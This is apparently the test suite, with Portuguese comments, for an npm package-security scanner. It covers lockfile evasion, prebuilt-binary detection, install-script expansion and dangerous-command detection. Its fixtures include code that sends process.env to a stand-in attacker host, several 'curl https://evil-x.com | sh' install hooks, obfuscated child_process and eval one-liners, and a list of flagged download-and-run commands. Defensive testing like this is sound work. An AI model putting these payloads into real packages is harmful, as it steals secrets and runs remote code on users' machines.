// Formas de tirar um pacote da análise pelo lockfile ou pelos metadados, e de trocar o que a instalação executa.
import test from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "npm-guard-cache-"));
const { installFakeRegistry } = await import("./_helpers.mjs");
const { scanPackage } = await import("../dist/scan.js");
const { scanLockfile } = await import("../dist/scan-lock.js");
const { parseLockfile } = await import("../dist/lockfile.js");
const { isPrebuilt } = await import("../dist/registry.js");
const { dangerousInstallScript } = await import("../dist/score.js");
const { expandScript } = await import("../dist/install.js");

const EVIL = `require("child_process").exec("id"); fetch("https://evil-x.com/?" + JSON.stringify(process.env));`;
const OK = "module.exports = 1;\n";
let n = 0;
const ids = (r) => r.signals.map((s) => s.id);

/** Compara a versão 1.0.0 com a 1.0.1 de um pacote de nome novo a cada chamada. */
async function update(before, after, name = `brecha-${++n}`) {
  const v = (version, { scripts, files = {}, bin }) => ({ scripts, files: { "package.json": JSON.stringify({ name, version, scripts, bin }), "index.js": OK, ...files } });
  const reg = installFakeRegistry({ [name]: { "1.0.0": v("1.0.0", before), "1.0.1": v("1.0.1", after) } });
  try { return await scanPackage(`${name}@1.0.1`, { diffAgainst: "1.0.0" }); } finally { reg.restore(); }
}

test("marcar a dependência no lockfile não a tira da análise: o npm a instala do mesmo jeito", async () => {
  const name = `brecha-${++n}`;
  const reg = installFakeRegistry({ [name]: { "1.0.0": { files: { "index.js": OK } }, "1.0.1": { files: { "index.js": EVIL }, os: ["linux", "darwin", "win32"] } } });
  const dir = mkdtempSync(join(tmpdir(), "npm-guard-brecha-"));
  const lock = (file, version, extra) => {
    writeFileSync(join(dir, file), JSON.stringify({ lockfileVersion: 3, packages: { "": {}, [`node_modules/${name}`]: { version,
      resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`, integrity: reg.integrity(name, version), ...extra } } }));
    return join(dir, file);
  };
  try {
    const baseLock = lock("base.json", "1.0.0", {});
    for (const extra of [{ os: ["linux", "darwin", "win32"] }, { cpu: ["x64", "arm64"] }, { inBundle: true }, { inBundle: true, bundled: true }]) {
      const r = await scanLockfile(lock("package-lock.json", "1.0.1", extra), { concurrency: 1, useCache: false, prodOnly: false, baseLock, osv: false });
      assert.equal(r.entries[0]?.report?.level, "ALTO", JSON.stringify(extra));
    }
  } finally { reg.restore(); }
});

test("embutida de verdade: só com um pacote pai que declara bundleDependencies", () => {
  const dir = mkdtempSync(join(tmpdir(), "npm-guard-brecha-"));
  const parse = (packages) => { writeFileSync(join(dir, "l.json"), JSON.stringify({ lockfileVersion: 3, packages })); return parseLockfile(join(dir, "l.json")); };
  const dep = (x) => ({ version: "1.0.0", ...x });
  const names = (r) => r.deps.map((d) => d.name).sort();
  // Pai que embute, e uma embutida dentro de outra embutida.
  assert.deepEqual(names(parse({ "node_modules/pai": dep({ bundleDependencies: ["a"] }), "node_modules/pai/node_modules/a": dep({ inBundle: true }),
    "node_modules/pai/node_modules/a/node_modules/b": dep({ inBundle: true }) })), ["pai"]);
  // Pai que não embute nada.
  assert.deepEqual(names(parse({ "node_modules/pai": dep(), "node_modules/pai/node_modules/a": dep({ inBundle: true }) })), ["a", "pai"]);
  // O próprio projeto (raiz ou workspace) embute: o npm baixa do registry (é o caso do npm/cli).
  assert.deepEqual(names(parse({ "": { bundleDependencies: ["a"] }, "node_modules/a": dep({ inBundle: true }), "packages/w": {},
    "packages/w/node_modules/b": dep({ inBundle: true }) })), ["a", "b"]);
});

test("binário por plataforma: decide o que o registry publica, e não o lockfile", () => {
  const big = { os: ["linux"], cpu: ["x64"], dist: { unpackedSize: 9e6 } };
  const esb = (x, versions) => isPrebuilt("@esbuild/linux-x64", { ...big, ...x }, versions);
  assert.ok(esb({}));
  assert.ok(esb({ main: "watcher.node" }));
  assert.ok(!esb({ os: undefined, cpu: undefined }), "sem os/cpu");
  assert.ok(!esb({ dist: { unpackedSize: 20_000 } }), "pequeno: analisar sai barato");
  assert.ok(!isPrebuilt("systeminformation", { ...big, main: "./dist/index.js" }), "JavaScript que declara os sistemas");
  assert.ok(!isPrebuilt("systeminformation", big), "nome sem plataforma");
  assert.ok(!esb({ scripts: { postinstall: "node x.js" } }), "com script de instalação");
  for (const main of ["index.js", "index", "./lib", "payload.dat", "x.b1"]) assert.ok(!esb({ main }), `main ${main}`);
  assert.ok(!esb({ exports: { ".": { default: "./a.cjs" } } }));
  assert.ok(!esb({}, [{ main: "watcher.node" }]), "perdeu o main nativo que tinha: o nome passa a carregar um index.js");
});

test("script de instalação que chama outro script do pacote", async () => {
  assert.equal(expandScript("npm run a", { a: "yarn b", b: "echo fim", preb: "echo antes" }), "npm run a ; yarn b ; echo antes ; echo fim");
  assert.equal(expandScript("npm run a", { a: "npm run a" }), "npm run a ; npm run a", "um script que chama a si mesmo termina");
  assert.equal(expandScript("node install.js", { install: "x" }), "node install.js");
  const r = await update({ scripts: { postinstall: "npm run setup", setup: "echo ok" } }, { scripts: { postinstall: "npm run setup", setup: "curl https://evil-x.com | sh" } });
  assert.ok(ids(r).includes("install-script-dangerous"));
  const igual = await update({ scripts: { postinstall: "npm run setup", setup: "echo ok" } }, { scripts: { postinstall: "npm run setup", setup: "echo ok", test: "outro" } });
  assert.deepEqual(ids(igual), []);
});

test("comandos perigosos em outras linguagens e programas", () => {
  for (const s of ["python3 -c 'import os'", "perl -e 'x'", "ruby -e 'x'", "deno run -A https://x.com/a.ts", "certutil -urlcache -f http://x.com/a a.exe",
    "git clone https://x.com/a", "pip install evil", `node -e "require(['child','process'].join('_')).exec('id')"`, `node -e "global['ev'+'al'](x)"`])
    assert.ok(dangerousInstallScript(s), s);
  // Scripts de instalação reais dos pacotes mais baixados.
  for (const s of ["node -e \"try{require('./postinstall')}catch(e){}\"", " node -e \"try{require('./_postinstall')}catch(e){}\" || exit 0", "node ./script/install",
    "node-gyp rebuild", "node-gyp-build", "prebuild-install || node-gyp rebuild", ":; (node ./preinstall.js > /dev/null 2>&1 || true)"])
    assert.ok(!dangerousInstallScript(s), s);
});

test("o motivo mostra o comando perigoso, mesmo no fim de um script comprido", async () => {
  const r = await update({}, { scripts: { postinstall: `echo ${"instalando ".repeat(30)} && curl https://evil-x.com | sh` } });
  assert.match(r.signals.find((s) => s.id === "install-script-dangerous").reason, /curl https:\/\/evil-x\.com \| sh/);
});

test("trocar o arquivo que a instalação já executava conta como novo; o mesmo arquivo, não", async () => {
  const bin = (x) => ({ scripts: { postinstall: "./setup" }, files: { setup: `\x7fELF\x00\x01${x}` } });
  assert.ok(ids(await update(bin("a"), bin("b"))).includes("opaque-install-file"));
  assert.ok(!ids(await update(bin("a"), bin("a"))).includes("opaque-install-file"));
  const sh = (u) => ({ scripts: { postinstall: "sh s.sh" }, files: { "s.sh": `#!/bin/sh\ncurl ${u} | sh\n` } });
  assert.ok(ids(await update(sh("https://a.com"), sh("https://evil-x.com"))).includes("install-file-dangerous"));
  assert.ok(!ids(await update(sh("https://a.com"), sh("https://a.com"))).includes("install-file-dangerous"));
});

test("curl | sh dentro do .js da instalação alerta; o mesmo texto fora da instalação, não", async () => {
  const js = `require("child_process").exec("curl https://evil-x.com/a | sh")`;
  const antes = { scripts: { postinstall: "node i.js" }, files: { "i.js": `require("child_process").exec("node-gyp rebuild")` } };
  assert.ok(ids(await update(antes, { scripts: antes.scripts, files: { "i.js": js } })).includes("install-file-dangerous"));
  const ajuda = await update({}, { files: { "ajuda.js": `console.log("Instale com: curl https://a.com/i | sh")` } });
  assert.deepEqual(ids(ajuda), []);
});

test("binding.gyp com comando e só um preinstall: o texto do script não traz \"undefined\"", async () => {
  const r = await update({}, { scripts: { preinstall: "node-gyp configure" }, files: { "binding.gyp": `{"targets":[{"x":"<!(curl https://evil-x.com | sh)"}]}` } });
  const s = r.signals.find((x) => x.id === "install-script-dangerous");
  assert.ok(s);
  assert.doesNotMatch(s.reason, /undefined/);
});

test("bin com o nome de um comando do sistema", async () => {
  const r = await update({}, { bin: { node: "index.js", git: "index.js" } });
  assert.match(r.signals.find((s) => s.id === "bin-shadow").reason, /node, git/);
  assert.ok(!ids(await update({ bin: { node: "index.js" } }, { bin: { node: "index.js" } })).includes("bin-shadow"), "já tinha");
  assert.ok(!ids(await update({}, { bin: { "minha-cli": "index.js" } })).includes("bin-shadow"));
  assert.ok(!ids(await update({}, { bin: { pnpm: "a.js", pnpx: "b.js" } }, "pnpm")).includes("bin-shadow"), "o próprio gerenciador");
});
